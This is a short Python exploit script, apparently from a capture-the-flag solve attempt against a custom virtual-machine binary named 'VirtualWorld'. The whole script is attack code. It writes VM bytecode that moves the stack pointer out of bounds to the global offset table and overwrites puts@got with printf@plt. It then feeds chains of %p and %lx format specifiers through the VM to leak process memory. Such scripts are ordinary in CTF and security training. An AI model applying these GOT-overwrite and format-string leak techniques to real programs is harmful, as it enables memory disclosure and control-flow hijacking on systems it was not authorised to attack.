#!/usr/bin/env python3
import subprocess
from pathlib import Path

BIN = Path("solve/attempt-codex-01/VirtualWorld")
PROG = Path("solve/attempt-codex-01/format_leak_program.bin")
R0, R1, R2, R3, SP, IP = 0xF0, 0xF1, 0xF2, 0xF3, 0xFE, 0xFF
MASK = (1 << 64) - 1


def line(x): return x + b"\n"
def put(reg, val, size=8): return bytes([0x19, reg]) + val.to_bytes(size, "big")
def move(src, dst): return bytes([0x20, src, dst])
def push_bytes(bs):
    bs = bs[:8].ljust(8, b"\0")
    return bytes([0x11]) + int.from_bytes(bs, "little").to_bytes(8, "big")
def print_op(): return b"\x10"


def build(fmt: bytes):
    chunks = [fmt[i:i+8] for i in range(0, len(fmt), 8)]
    prog = []
    for c in chunks:
        prog.append(line(push_bytes(c)))
    prog += [
        line(put(R0, (0x602018 - 0x6020e0) & MASK, 8)),
        line(move(R0, SP)),
        line(push_bytes((0x400540).to_bytes(8, "little"))),  # puts@got = printf@plt
        line(put(R0, 0, 1)),
        line(put(R3, R0, 1)),
        line(print_op()),
    ]
    return b"".join(prog)


def run(fmt):
    PROG.write_bytes(build(fmt))
    p = subprocess.run([str(BIN), str(PROG)], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=5)
    return p.stdout.decode("latin1", "replace")


def main():
    for fmt in [b"%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p\n",
                b"%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx.%lx\n"]:
        print("FMT", fmt)
        print(run(fmt))


if __name__ == "__main__":
    main()
